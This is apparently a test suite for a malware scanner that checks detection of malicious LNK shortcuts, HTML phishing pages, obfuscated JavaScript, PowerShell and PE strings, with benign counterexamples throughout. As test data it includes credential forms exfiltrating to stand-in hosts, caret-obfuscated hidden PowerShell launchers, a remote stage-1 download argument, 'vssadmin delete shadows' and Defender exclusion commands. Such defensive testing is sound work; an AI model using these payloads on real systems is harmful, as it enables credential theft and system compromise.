"""Tests for Spec 019 (DET-004): Real-World Detection Hardening.

Covers all 5 workstreams plus strict anti-FP counterexamples:
* Paket A: GEN_DEOBF_LIMIT completeness weight (20, AV-clean discount immune)
* Paket B: Full MS-SHLLINK parsing (LinkTargetIDList, LinkInfo, CNRL, ExtraData)
           and LNK argument deobfuscation / padding evasion / benign viewer guard
* Paket C: Executable .hta, decodeURIComponent/decodeURI, HTML_OBFUSCATED_SCRIPT,
           depth=1 deobfuscated HTML re-parse, HTML_EXTERNAL_REDIRECT, JS exfil
* Paket D: Disjoint script token sets & high-signal single-token script escalation
* Paket E: 3-state Authenticode calibration for PE_STRINGS_SUSPICIOUS
"""

from __future__ import annotations

import struct
import time
from pathlib import Path
from urllib.parse import quote

import pytest

from malaz.analysis.clamav import ClamAVScanner
from malaz.analysis.windows_av import WindowsDefenderScanner
from malaz.core.dispatcher import Dispatcher
from malaz.core.js_deobf import deobfuscate_js_detailed
from malaz.core.lnk import parse_lnk
from malaz.core.scoring import compute_score
from malaz.core.script_deobf import DeobfBudget
from malaz.core.suspicious_tokens import (
    PE_HIGH_SIGNAL_TOKENS,
    SCRIPT_HIGH_SIGNAL_TOKENS,
    SCRIPT_MALWARE_TOKENS,
    SUSPICIOUS_COMMAND_TOKENS,
)
from malaz.models import (
    CAT_AV,
    AnalysisContext,
    Indicator,
    RiskLevel,
    Severity,
)
from malaz.pipelines.pe_pipeline import PePipeline

_LNK_CLSID = (
    b"\x01\x14\x02\x00\x00\x00\x00\x00\xc0\x00\x00\x00\x00\x00\x00\x46"
)


def _scan(tmp_path: Path, name: str, data: bytes):
    p = tmp_path / name
    p.write_bytes(data)
    d = Dispatcher(
        av_scanner=WindowsDefenderScanner(enabled=False),
        clam_scanner=ClamAVScanner(enabled=False),
    )
    return d.scan_path(p)


def _rule_ids(res) -> set[str]:
    return {i.rule_id for i in res.all_indicators()}


def _build_lnk(
    *,
    idlist_items: list[bytes] | None = None,
    link_info: bytes | None = None,
    relative_path: str = "",
    arguments: str = "",
    extra_blocks: list[bytes] | None = None,
    unicode_strings: bool = True,
) -> bytes:
    flags = 0
    if idlist_items is not None:
        flags |= 1 << 0
    if link_info is not None:
        flags |= 1 << 1
    if relative_path:
        flags |= 1 << 3
    if arguments:
        flags |= 1 << 5
    if unicode_strings:
        flags |= 1 << 7

    hdr = bytearray(76)
    hdr[0:4] = b"\x4c\x00\x00\x00"
    hdr[4:20] = _LNK_CLSID
    hdr[20:24] = struct.pack("<I", flags)

    body = bytearray()
    if idlist_items is not None:
        raw_items = b"".join(idlist_items) + b"\x00\x00"
        body += struct.pack("<H", len(raw_items)) + raw_items
    if link_info is not None:
        body += link_info
    for val in (relative_path, arguments):
        if val:
            if unicode_strings:
                enc = val.encode("utf-16-le")
                body += struct.pack("<H", len(val)) + enc
            else:
                enc = val.encode("cp1252")
                body += struct.pack("<H", len(enc)) + enc
    if extra_blocks:
        for blk in extra_blocks:
            body += blk
        body += struct.pack("<I", 0)  # TerminalBlock
    return bytes(hdr) + bytes(body)


def _make_link_info(
    *,
    local_base_path: str = "",
    net_name: str = "",
    common_suffix: str = "",
    unicode: bool = False,
    set_local_flag: bool = True,
) -> bytes:
    li_flags = 0
    if local_base_path and set_local_flag:
        li_flags |= 0x01
    if net_name:
        li_flags |= 0x02

    hdr_size = 0x24 if unicode else 0x1C
    payload = bytearray()
    vol_off = 0
    lbp_a_off = 0
    lbp_u_off = 0
    cnrl_off = 0
    cps_a_off = 0
    cps_u_off = 0

    if local_base_path:
        if unicode:
            lbp_u_off = hdr_size + len(payload)
            payload += local_base_path.encode("utf-16-le") + b"\x00\x00"
        else:
            lbp_a_off = hdr_size + len(payload)
            payload += local_base_path.encode("cp1252") + b"\x00"

    if net_name:
        cnrl_off = hdr_size + len(payload)
        if unicode:
            net_a = net_name.encode("cp1252") + b"\x00"
            net_u = net_name.encode("utf-16-le") + b"\x00\x00"
            # MS-SHLLINK §2.3.2: NetNameOffset > 0x14 enables NetNameOffsetUnicode at +20.
            net_off_a = 28
            net_off_u = 28 + len(net_a)
            cnrl_hdr = struct.pack(
                "<IIIIIII",
                28 + len(net_a) + len(net_u),
                0,
                net_off_a,
                0,
                0,
                net_off_u,
                0,
            )
            payload += cnrl_hdr + net_a + net_u
        else:
            net_a = net_name.encode("cp1252") + b"\x00"
            cnrl_hdr = struct.pack("<IIIII", 20 + len(net_a), 0, 20, 0, 0)
            payload += cnrl_hdr + net_a

    if common_suffix:
        if unicode:
            cps_u_off = hdr_size + len(payload)
            payload += common_suffix.encode("utf-16-le") + b"\x00\x00"
        else:
            cps_a_off = hdr_size + len(payload)
            payload += common_suffix.encode("cp1252") + b"\x00"

    total = hdr_size + len(payload)
    if unicode:
        hdr = struct.pack(
            "<IIIIIIIII",
            total,
            hdr_size,
            li_flags,
            vol_off,
            lbp_a_off,
            cnrl_off,
            cps_a_off,
            lbp_u_off,
            cps_u_off,
        )
    else:
        hdr = struct.pack(
            "<IIIIIII",
            total,
            hdr_size,
            li_flags,
            vol_off,
            lbp_a_off,
            cnrl_off,
            cps_a_off,
        )
    return hdr + bytes(payload)


def _make_env_extra_block(target: str) -> bytes:
    ansi = target.encode("cp1252")[:259].ljust(260, b"\x00")
    uni = target.encode("utf-16-le")[:518].ljust(520, b"\x00")
    return struct.pack("<II", 788, 0xA0000001) + ansi + uni


def _minimal_pe(payload: bytes) -> bytes:
    e_lfanew = 0x80
    dos = bytearray(e_lfanew)
    dos[0:2] = b"MZ"
    struct.pack_into("<I", dos, 0x3C, e_lfanew)

    sig = b"PE\x00\x00"
    coff = struct.pack("<HHIIIHH", 0x014C, 1, 0x65000000, 0, 0, 0xE0, 0x0102)
    opt = bytearray(0xE0)
    struct.pack_into("<H", opt, 0, 0x010B)
    struct.pack_into("<I", opt, 16, 0x1000)
    struct.pack_into("<I", opt, 28, 0x00400000)
    struct.pack_into("<I", opt, 32, 0x1000)
    struct.pack_into("<I", opt, 36, 0x200)
    struct.pack_into("<I", opt, 56, 0x3000)
    struct.pack_into("<I", opt, 60, 0x200)
    struct.pack_into("<H", opt, 70, 0x0140)  # ASLR + DEP
    struct.pack_into("<I", opt, 92, 16)

    raw_size = max(0x200, ((len(payload) + 0x1FF) // 0x200) * 0x200)
    sec = bytearray(40)
    sec[0:5] = b".text"
    struct.pack_into("<I", sec, 8, len(payload))
    struct.pack_into("<I", sec, 12, 0x1000)
    struct.pack_into("<I", sec, 16, raw_size)
    struct.pack_into("<I", sec, 20, 0x200)
    struct.pack_into("<I", sec, 36, 0x60000020)

    head = bytes(dos) + sig + coff + bytes(opt) + bytes(sec)
    head = head.ljust(0x200, b"\x00")
    body = payload.ljust(raw_size, b"\x00")
    return head + body


# ---------------------------------------------------------------------------
# Token invariants (Goldfish Nit #1)
# ---------------------------------------------------------------------------


def test_suspicious_token_sets_are_disjoint_and_closed() -> None:
    base_set = set(SUSPICIOUS_COMMAND_TOKENS)
    script_set = set(SCRIPT_MALWARE_TOKENS)
    assert base_set.isdisjoint(script_set), "Duplicate tokens between base and script sets"
    assert base_set >= PE_HIGH_SIGNAL_TOKENS
    assert (base_set | script_set) >= SCRIPT_HIGH_SIGNAL_TOKENS
    assert "activexobject" not in script_set, "Avoid IE XHR polyfill 2-token FP"


# ---------------------------------------------------------------------------
# Paket A: GEN_DEOBF_LIMIT completeness weight & AV-discount immunity
# ---------------------------------------------------------------------------


def test_gen_deobf_limit_carries_yellow_weight_and_survives_av_clean(
    tmp_path: Path,
) -> None:
    # Oversized script (>512 KiB) forces GEN_DEOBF_LIMIT in explicit JS mode.
    big_js = ("var a = 'x';\n" * 60_000).encode("utf-8")
    res = _scan(tmp_path, "oversize.js", big_js)
    lim = next((i for i in res.all_indicators() if i.rule_id == "GEN_DEOBF_LIMIT"), None)
    assert lim is not None
    assert lim.weight == 20
    assert lim.severity == Severity.MEDIUM
    assert res.risk_level >= RiskLevel.YELLOW
    assert res.is_incomplete is True

    # Even with two clean AV votes (-8 discount), score stays >= 20 (YELLOW).
    with_av_clean = [
        *res.all_indicators(),
        Indicator("AV_CLEAN", "Defender clean", "", Severity.INFO, CAT_AV, weight=0),
        Indicator("CLAMAV_CLEAN", "ClamAV clean", "", Severity.INFO, CAT_AV, weight=0),
    ]
    bd = compute_score(with_av_clean)
    assert bd.score >= 20
    assert bd.risk_level == RiskLevel.YELLOW


def test_benign_minified_js_bundle_does_not_trigger_deobf_limit(tmp_path: Path) -> None:
    bundle = (
        "/* minified utility bundle */"
        + "".join(f"function f{i}(x){{return x+{i};}}" for i in range(400))
    ).encode("utf-8")
    res = _scan(tmp_path, "vendor.min.js", bundle)
    assert "GEN_DEOBF_LIMIT" not in _rule_ids(res)
    assert res.risk_level == RiskLevel.GREEN


# ---------------------------------------------------------------------------
# Paket B: MS-SHLLINK parsing & LNK argument hardening
# ---------------------------------------------------------------------------


def test_lnk_parses_link_info_local_and_cnrl_unicode_and_ansi() -> None:
    li_ansi = _make_link_info(
        local_base_path=r"C:\Windows\System32",
        net_name=r"\\filesrv\share",
        common_suffix="cmd.exe",
        unicode=False,
    )
    info = parse_lnk(_build_lnk(link_info=li_ansi, arguments="/c whoami"))
    assert info.local_base_path == r"C:\Windows\System32\cmd.exe"
    assert info.network_share == r"\\filesrv\share\cmd.exe"

    li_uni = _make_link_info(
        local_base_path=r"C:\Windows\SysWOW64",
        net_name=r"\\cdn.example\pub",
        common_suffix="conhost.exe",
        unicode=True,
    )
    info_u = parse_lnk(_build_lnk(link_info=li_uni, arguments="--headless"))
    assert info_u.local_base_path == r"C:\Windows\SysWOW64\conhost.exe"
    assert info_u.network_share == r"\\cdn.example\pub\conhost.exe"

    # LinkInfoFlags bit 0 unset must NOT read header bytes as LocalBasePath.
    li_no_flag = _make_link_info(
        local_base_path=r"C:\Windows\System32\cmd.exe",
        set_local_flag=False,
    )
    info_nf = parse_lnk(_build_lnk(link_info=li_no_flag))
    assert info_nf.local_base_path == ""


def test_lnk_parses_idlist_beef0004_and_preserves_cursor_past_65_dummy_items() -> None:
    # Drive item (0x2F) + File Entry (0x32 ANSI + 0xBEEF0004 v7 UTF-16LE long name).
    drive_body = b"\x2fC:\\\x00"
    drive_item = struct.pack("<H", 2 + len(drive_body)) + drive_body

    # 0xBEEF0004 version 7: UTF-16LE long name starts at offset 38 from ext start.
    long_name = "powershell.exe".encode("utf-16-le") + b"\x00\x00"
    ext_hdr = bytearray(38)
    struct.pack_into("<HHI", ext_hdr, 0, 38 + len(long_name) + 2, 0x0007, 0xBEEF0004)
    primary = bytearray(12) + b"POWERS~1.EXE\x00\x00"
    first_ext_off = 2 + len(primary)
    ext_block = bytes(ext_hdr) + long_name + struct.pack("<H", first_ext_off)
    file_item = struct.pack("<H", 2 + len(primary) + len(ext_block)) + bytes(primary) + ext_block
    # Set type byte at offset 2 to 0x32 (file entry)
    file_item = file_item[:2] + b"\x32" + file_item[3:]

    # Prepend 65 dummy items before LinkInfo/StringData to test cursor invariant!
    dummy = struct.pack("<H", 4) + b"\x00\x00"
    items_65 = [dummy] * 65
    env_blk = _make_env_extra_block(r"%windir%\system32\cmd.exe")
    blob_65 = _build_lnk(
        idlist_items=items_65,
        arguments="/c calc",
        extra_blocks=[env_blk],
    )
    info_65 = parse_lnk(blob_65)
    assert info_65.arguments == "/c calc"
    assert info_65.env_target == r"%windir%\system32\cmd.exe"

    info_id = parse_lnk(_build_lnk(idlist_items=[drive_item, file_item]))
    assert "powershell.exe" in info_id.idlist_target.lower()


def test_lnk_env_target_triggers_high_risk_without_relative_path(tmp_path: Path) -> None:
    env_blk = _make_env_extra_block(r"%comspec%")
    blob = _build_lnk(arguments="/c echo test", extra_blocks=[env_blk])
    res = _scan(tmp_path, "env_dropper.lnk", blob)
    arg_ind = next(i for i in res.all_indicators() if i.rule_id == "LNK_ARGUMENTS")
    assert arg_ind.severity == Severity.HIGH
    assert arg_ind.weight == 30
    assert res.risk_level >= RiskLevel.YELLOW


def test_lnk_padding_evasion_and_caret_deobf_and_benign_viewers(tmp_path: Path) -> None:
    # 1. Whitespace padding evasion -> HIGH 30 even with neutral target
    padded = _build_lnk(
        relative_path="helper.exe",
        arguments=(" " * 48) + "/c whoami",
    )
    res_pad = _scan(tmp_path, "padded.lnk", padded)
    arg_pad = next(i for i in res_pad.all_indicators() if i.rule_id == "LNK_ARGUMENTS")
    assert arg_pad.weight == 30

    # 2. Newline hiding evasion -> HIGH 30
    nl_lnk = _build_lnk(relative_path="helper.exe", arguments="safe\r\n/c evil")
    res_nl = _scan(tmp_path, "nl.lnk", nl_lnk)
    arg_nl = next(i for i in res_nl.all_indicators() if i.rule_id == "LNK_ARGUMENTS")
    assert arg_nl.weight == 30

    # 3. Benign browser shortcut with https URL stays GREEN 15
    chrome_lnk = _build_lnk(
        link_info=_make_link_info(local_base_path=r"C:\Program Files\Google\Chrome\chrome.exe"),
        arguments="--app=https://intranet.example.org/dashboard",
    )
    res_chrome = _scan(tmp_path, "dashboard.lnk", chrome_lnk)
    assert res_chrome.risk_level == RiskLevel.GREEN
    assert res_chrome.score == 15

    # 4. Benign AcroRd32 opening powershell_guide.pdf must NOT trigger substring FP
    pdf_lnk = _build_lnk(
        link_info=_make_link_info(local_base_path=r"C:\Program Files\Adobe\AcroRd32.exe"),
        arguments=r"C:\docs\powershell_guide.pdf",
    )
    res_pdf = _scan(tmp_path, "guide.lnk", pdf_lnk)
    assert res_pdf.risk_level == RiskLevel.GREEN
    assert res_pdf.score == 15

    # 5. Benign mycmd_viewer.exe must NOT match cmd
    mycmd_lnk = _build_lnk(
        link_info=_make_link_info(local_base_path=r"C:\Tools\mycmd_viewer.exe"),
        arguments="readme.txt",
    )
    res_mycmd = _scan(tmp_path, "mycmd.lnk", mycmd_lnk)
    assert res_mycmd.risk_level == RiskLevel.GREEN
    assert res_mycmd.score == 15


# ---------------------------------------------------------------------------
# Paket C: .hta, decodeURIComponent, HTML_OBFUSCATED_SCRIPT, HTML_EXTERNAL_REDIRECT
# ---------------------------------------------------------------------------


def test_hta_executable_rule_fires_on_active_hta_and_skips_plain_text(
    tmp_path: Path,
) -> None:
    # Branch 1: <HTA:APPLICATION> tag even without <script> or .hta extension
    hta_decl_html = b"<html><head><HTA:APPLICATION ID='x' SHOWINTASKBAR='no'/></head></html>"
    res_decl = _scan(tmp_path, "embedded_hta.html", hta_decl_html)
    assert "HTML_HTA_EXECUTABLE" in _rule_ids(res_decl)
    assert res_decl.risk_level >= RiskLevel.YELLOW

    # Branch 2: .hta file with active <script> and NO <HTA:APPLICATION> tag
    hta_script_only = b"<script>var x = 1;</script>"
    res_scr = _scan(tmp_path, "script_only.hta", hta_script_only)
    assert "HTML_HTA_EXECUTABLE" in _rule_ids(res_scr)
    assert res_scr.risk_level >= RiskLevel.YELLOW

    # Plain text .hta (like corpus_v2/benign_script_6_0.hta) stays GREEN 0
    plain_hta = b"echo 'hello 6/0'\nprint('normal document text')\nGet-Date\n"
    res_ben = _scan(tmp_path, "benign_note.hta", plain_hta)
    assert "HTML_HTA_EXECUTABLE" not in _rule_ids(res_ben)
    assert res_ben.risk_level == RiskLevel.GREEN
    assert res_ben.score == 0


def test_js_decode_uri_component_and_budget_guard() -> None:
    encoded = quote('<form action="https://evil.example/p"><input type="password"></form>', safe="")
    js = f"document.write(decodeURIComponent('{encoded}'));"
    res = deobfuscate_js_detailed(js, explicit_script=True)
    assert "<form" in res.text
    assert "decode_uri_component" in res.techniques
    assert "decode_uri_component" in res.high_confidence_techniques

    # Pre-allocation budget guard: huge literal must set limit_hit without huge decode.
    small_budget = DeobfBudget(max_total_chars=64)
    huge_js = "decodeURIComponent('" + ("%41" * 200) + "')"
    res_lim = deobfuscate_js_detailed(huge_js, explicit_script=True, budget=small_budget)
    assert res_lim.limit_hit is True

    # Unclosed quote O(N) safety
    started = time.perf_counter()
    adv = "decodeURIComponent('" * 5000
    deobfuscate_js_detailed(adv, explicit_script=True)
    assert time.perf_counter() - started < 1.5


def test_html_obfuscated_script_and_depth1_credential_form_reparse(
    tmp_path: Path,
) -> None:
    inner_html = '<form action="https://phish.example/steal"><input type="password" name="pw"></form>'
    encoded = quote(inner_html, safe="")
    page = (
        "<!DOCTYPE html><html><body><script>"
        f"document.write(decodeURIComponent('{encoded}'));"
        "</script></body></html>"
    ).encode()
    res = _scan(tmp_path, "obf_phish.html", page)
    ids = _rule_ids(res)
    assert "HTML_OBFUSCATED_SCRIPT" in ids
    assert "HTML_CREDENTIAL_FORM" in ids
    assert res.risk_level == RiskLevel.RED


def test_html_obfuscated_script_benign_counterexamples_stay_green_zero(
    tmp_path: Path,
) -> None:
    # Variable arg in location.href = decodeURIComponent(nextUrl) and myFunction(atob(x))
    benign_js = (
        b"<!DOCTYPE html><html><body><p>Welcome to the portal documentation.</p>"
        b"<script>"
        b"var nextUrl = new URLSearchParams(location.search).get('next');"
        b"if (nextUrl) { window.location.href = decodeURIComponent(nextUrl); }"
        b"function myFunction(v) { return v; }"
        b"myFunction(atob(userToken));"
        b"</script>"
        b"<pre>eval(atob('YWJj'))</pre>"
        b"</body></html>"
    )
    res = _scan(tmp_path, "sso_helper.html", benign_js)
    assert "HTML_OBFUSCATED_SCRIPT" not in _rule_ids(res)
    assert res.risk_level == RiskLevel.GREEN
    assert res.score == 0


def test_html_external_redirect_stub_vs_benign_article_and_localhost(
    tmp_path: Path,
) -> None:
    stub = b'<!DOCTYPE html><html><body><script>window.location.replace("https://evil.example/login");</script></body></html>'
    res_stub = _scan(tmp_path, "redir.html", stub)
    assert "HTML_EXTERNAL_REDIRECT" in _rule_ids(res_stub)
    assert res_stub.risk_level == RiskLevel.YELLOW

    ip_meta = b'<!DOCTYPE html><html><head><meta http-equiv="refresh" content="0;url=http://198.51.100.42/auth"></head></html>'
    res_ip = _scan(tmp_path, "ip_redir.html", ip_meta)
    assert "HTML_EXTERNAL_REDIRECT" in _rule_ids(res_ip)

    # Benign localhost redirect stays GREEN 0
    local_stub = b'<!DOCTYPE html><html><body><script>window.location.href = "http://localhost:8080/app";</script></body></html>'
    res_loc = _scan(tmp_path, "local.html", local_stub)
    assert "HTML_EXTERNAL_REDIRECT" not in _rule_ids(res_loc)
    assert res_loc.score == 0

    # Benign article (>= 200 visible chars) stays GREEN 0
    body_text = "Documentation paragraph with helpful information. " * 8
    article = (
        f'<!DOCTYPE html><html><body><p>{body_text}</p>'
        f'<script>if (outdated) {{ window.location.href = "https://docs.example.org/v2"; }}</script>'
        f"</body></html>"
    ).encode()
    res_art = _scan(tmp_path, "article.html", article)
    assert "HTML_EXTERNAL_REDIRECT" not in _rule_ids(res_art)
    assert res_art.score == 0


def test_html_credential_form_same_chunk_js_exfil_vs_split_scripts(
    tmp_path: Path,
) -> None:
    # Same <script> chunk with URL variable + fetch -> caught!
    phish = (
        b'<!DOCTYPE html><html><body>'
        b'<input type="password" id="p">'
        b'<script>const ep = "https://collector.example/drop"; fetch(ep, {method: "POST"});</script>'
        b"</body></html>"
    )
    res_p = _scan(tmp_path, "var_fetch_phish.html", phish)
    assert "HTML_CREDENTIAL_FORM" in _rule_ids(res_p)

    # Separate <script> tags (local fetch + commented URL) -> stays GREEN 0
    benign = (
        b'<!DOCTYPE html><html><body>'
        b'<form action="/login"><input type="password" name="pw"></form>'
        b"<script>fetch('/login', {method: 'POST'});</script>"
        b"<script>// License: https://opensource.org/licenses/MIT</script>"
        b"</body></html>"
    )
    res_b = _scan(tmp_path, "split_benign.html", benign)
    assert "HTML_CREDENTIAL_FORM" not in _rule_ids(res_b)
    assert res_b.score == 0


# ---------------------------------------------------------------------------
# Paket D: Executable script single high-signal token & IE XHR polyfill
# ---------------------------------------------------------------------------


def test_script_high_signal_single_token_and_benign_counterexamples(
    tmp_path: Path,
) -> None:
    # Single high-signal abuse token in .ps1 -> YELLOW 25
    ps_hit = _scan(tmp_path, "disable.ps1", b"Add-MpPreference -ExclusionPath C:\\Temp\n")
    assert ps_hit.risk_level == RiskLevel.YELLOW
    assert ps_hit.score == 25

    # Single generic API token in .ps1 -> stays GREEN 15 (no YARA cradle)
    ps_gen = _scan(tmp_path, "fetch_docs.ps1", b"$wc = New-Object Net.WebClient\n")
    assert ps_gen.risk_level == RiskLevel.GREEN
    assert ps_gen.score == 15

    # IE XHR polyfill in .js must NOT hit 2 tokens (stays GREEN 15, NOT YELLOW 30)
    ie_polyfill = _scan(
        tmp_path,
        "xhr_polyfill.js",
        b"var xhr = new ActiveXObject('Msxml2.XMLHTTP');\n",
    )
    assert ie_polyfill.risk_level == RiskLevel.GREEN
    assert ie_polyfill.score == 15

    # Plain .txt documentation with Add-MpPreference stays GREEN 15
    doc_txt = _scan(tmp_path, "notes.txt", b"Admins configure Add-MpPreference carefully.\n")
    assert doc_txt.risk_level == RiskLevel.GREEN
    assert doc_txt.score == 15


# ---------------------------------------------------------------------------
# Paket E: 3-state Authenticode calibration for PE_STRINGS_SUSPICIOUS
# ---------------------------------------------------------------------------


@pytest.mark.parametrize(
    ("auth_status", "payload", "expected_weight", "expected_sev"),
    [
        # Valid Microsoft/vendor signature -> always weight 0
        ("Valid", b"powershell -nop -windowstyle hidden -encodedcommand AAA", 0, Severity.INFO),
        # Self-signed NotTrusted malware MUST NOT bypass to weight 0!
        ("NotTrusted", b"powershell -nop -windowstyle hidden -encodedcommand AAA", 15, Severity.MEDIUM),
        # Unsigned with high-signal token -> weight 15 (+ PE_UNSIGNED 5 = 20 YELLOW)
        ("NotSigned", b"powershell -executionpolicy bypass", 15, Severity.MEDIUM),
        # Unsigned with 2 generic tokens (cygcheck.exe shape) -> weight 5
        ("NotSigned", b"cmd.exe and certutil diagnostic output", 5, Severity.LOW),
        # Archive member (status is None) with high-signal -> weight 20 YELLOW
        (None, b"vssadmin delete shadows /all", 20, Severity.MEDIUM),
        # Archive member (status is None) with 1-2 generic tokens -> weight 0 (0 FP on signed EXEs in ZIP)
        (None, b"cmd.exe helper", 0, Severity.INFO),
    ],
)
def test_pe_strings_suspicious_three_state_calibration(
    monkeypatch,
    auth_status: str | None,
    payload: bytes,
    expected_weight: int,
    expected_sev: Severity,
) -> None:
    import malaz.pipelines.pe_pipeline as pe_mod

    monkeypatch.setattr(pe_mod, "authenticode_status", lambda _ctx: auth_status)
    monkeypatch.setattr(pe_mod, "_signature_facts", lambda _ctx: None)
    data = _minimal_pe(payload)
    ctx = AnalysisContext(
        path=Path("probe.exe"),
        data=data,
        size=len(data),
        detected_type="pe",
    )
    inds = PePipeline().analyze(ctx)
    hit = next(i for i in inds if i.rule_id == "PE_STRINGS_SUSPICIOUS")
    assert hit.weight == expected_weight
    assert hit.severity == expected_sev


# ---------------------------------------------------------------------------
# Pre-Merge Review r1 Regression Tests (Majors #2-#4 & Nits #5-#7)
# ---------------------------------------------------------------------------


def test_lnk_extra_data_capped_and_caret_deobf_and_remote_url_and_json_viewer(
    tmp_path: Path,
) -> None:
    # Major #2: >512 dummy ExtraData blocks before %comspec% must escalate to HIGH 30.
    dummy_blk = struct.pack("<II", 8, 0xA0000099)
    env_blk = _make_env_extra_block(r"%comspec%")
    capped_lnk = _build_lnk(
        arguments="/x benign_flag",
        extra_blocks=[dummy_blk] * 513 + [env_blk],
    )
    info = parse_lnk(capped_lnk)
    assert info.extra_data_capped is True
    res_cap = _scan(tmp_path, "capped_extra.lnk", capped_lnk)
    arg_cap = next(i for i in res_cap.all_indicators() if i.rule_id == "LNK_ARGUMENTS")
    assert arg_cap.weight == 30
    assert arg_cap.severity == Severity.HIGH

    # Nit #7: Caret-obfuscated LNK arguments uncover hidden command -> GEN_SCRIPT_DEOBFUSCATED
    caret_lnk = _build_lnk(
        relative_path="helper.exe",
        arguments="c^m^d /c p^o^w^e^r^s^h^e^l^l -nop -w hidden",
    )
    res_caret = _scan(tmp_path, "caret.lnk", caret_lnk)
    ids_caret = _rule_ids(res_caret)
    assert "GEN_SCRIPT_DEOBFUSCATED" in ids_caret
    assert "LNK_ARGUMENTS" in ids_caret
    assert res_caret.risk_level == RiskLevel.RED

    # Nit #7: Non-viewer executable with remote URL/UNC argument -> HIGH 30
    remote_lnk = _build_lnk(
        relative_path="custom_loader.exe",
        arguments="https://drop.example/stage1",
    )
    res_rem = _scan(tmp_path, "remote.lnk", remote_lnk)
    arg_rem = next(i for i in res_rem.all_indicators() if i.rule_id == "LNK_ARGUMENTS")
    assert arg_rem.weight == 30

    # Nit #5 & #6: Chrome shortcut opening a .json URL (+ drive-only IDList item) stays GREEN 15
    drive_only = struct.pack("<H", 7) + b"\x2fC:\\\x00"
    chrome_json = _build_lnk(
        idlist_items=[drive_only],
        link_info=_make_link_info(
            local_base_path=r"C:\Program Files\Google\Chrome\chrome.exe"
        ),
        arguments="--app=https://intranet.example.org/api/data.json",
    )
    res_cj = _scan(tmp_path, "chrome_json.lnk", chrome_json)
    assert res_cj.risk_level == RiskLevel.GREEN
    assert res_cj.score == 15


def test_lnk_read_cstr_ansi_bounds_missing_nul_in_large_linkinfo() -> None:
    # Major #3: Missing NUL byte in a large LinkInfo must stay bounded to 512 chars.
    big_payload = b"A" * 100_000
    hdr_size = 0x1C
    total = hdr_size + len(big_payload)
    li = struct.pack("<IIIIIII", total, hdr_size, 0x01, 0, hdr_size, 0, 0) + big_payload
    info = parse_lnk(_build_lnk(link_info=li))
    assert len(info.local_base_path) == 512


def test_web_localhost_subdomain_bypass_is_blocked(tmp_path: Path) -> None:
    # Major #4: localhost.evil.example and 127.0.0.1.nip.io are NOT local hosts!
    js_spoof = (
        b"<!DOCTYPE html><html><body>"
        b'<script>window.location.href = "https://localhost.evil.example/login";</script>'
        b"</body></html>"
    )
    res_js = _scan(tmp_path, "spoof_js.html", js_spoof)
    assert "HTML_EXTERNAL_REDIRECT" in _rule_ids(res_js)

    meta_spoof = (
        b"<!DOCTYPE html><html><head>"
        b'<meta http-equiv="refresh" content="0;url=http://127.0.0.1.nip.io/auth">'
        b"</head><body><script>var a=1;</script></body></html>"
    )
    res_meta = _scan(tmp_path, "spoof_meta.html", meta_spoof)
    assert "HTML_EXTERNAL_REDIRECT" in _rule_ids(res_meta)

    exfil_spoof = (
        b'<!DOCTYPE html><html><body><input type="password">'
        b'<script>const u = "https://localhost-auth.example/steal"; fetch(u);</script>'
        b"</body></html>"
    )
    res_exfil = _scan(tmp_path, "spoof_exfil.html", exfil_spoof)
    assert "HTML_CREDENTIAL_FORM" in _rule_ids(res_exfil)


@pytest.mark.parametrize(
    ("auth_status", "expected_weight", "expected_sev"),
    [
        ("Valid", 0, Severity.INFO),
        ("NotSigned", 15, Severity.MEDIUM),
        (None, 20, Severity.MEDIUM),
    ],
)
def test_pe_strings_three_generic_tokens_branch(
    monkeypatch,
    auth_status: str | None,
    expected_weight: int,
    expected_sev: Severity,
) -> None:
    # Nit #7: Explicitly test len(tokens) >= 3 with 0 PE_HIGH_SIGNAL_TOKENS.
    import malaz.pipelines.pe_pipeline as pe_mod

    monkeypatch.setattr(pe_mod, "authenticode_status", lambda _ctx: auth_status)
    monkeypatch.setattr(pe_mod, "_signature_facts", lambda _ctx: None)
    data = _minimal_pe(b"cmd.exe certutil schtasks")
    ctx = AnalysisContext(
        path=Path("three_generic.exe"),
        data=data,
        size=len(data),
        detected_type="pe",
    )
    inds = PePipeline().analyze(ctx)
    hit = next(i for i in inds if i.rule_id == "PE_STRINGS_SUSPICIOUS")
    assert hit.weight == expected_weight
    assert hit.severity == expected_sev
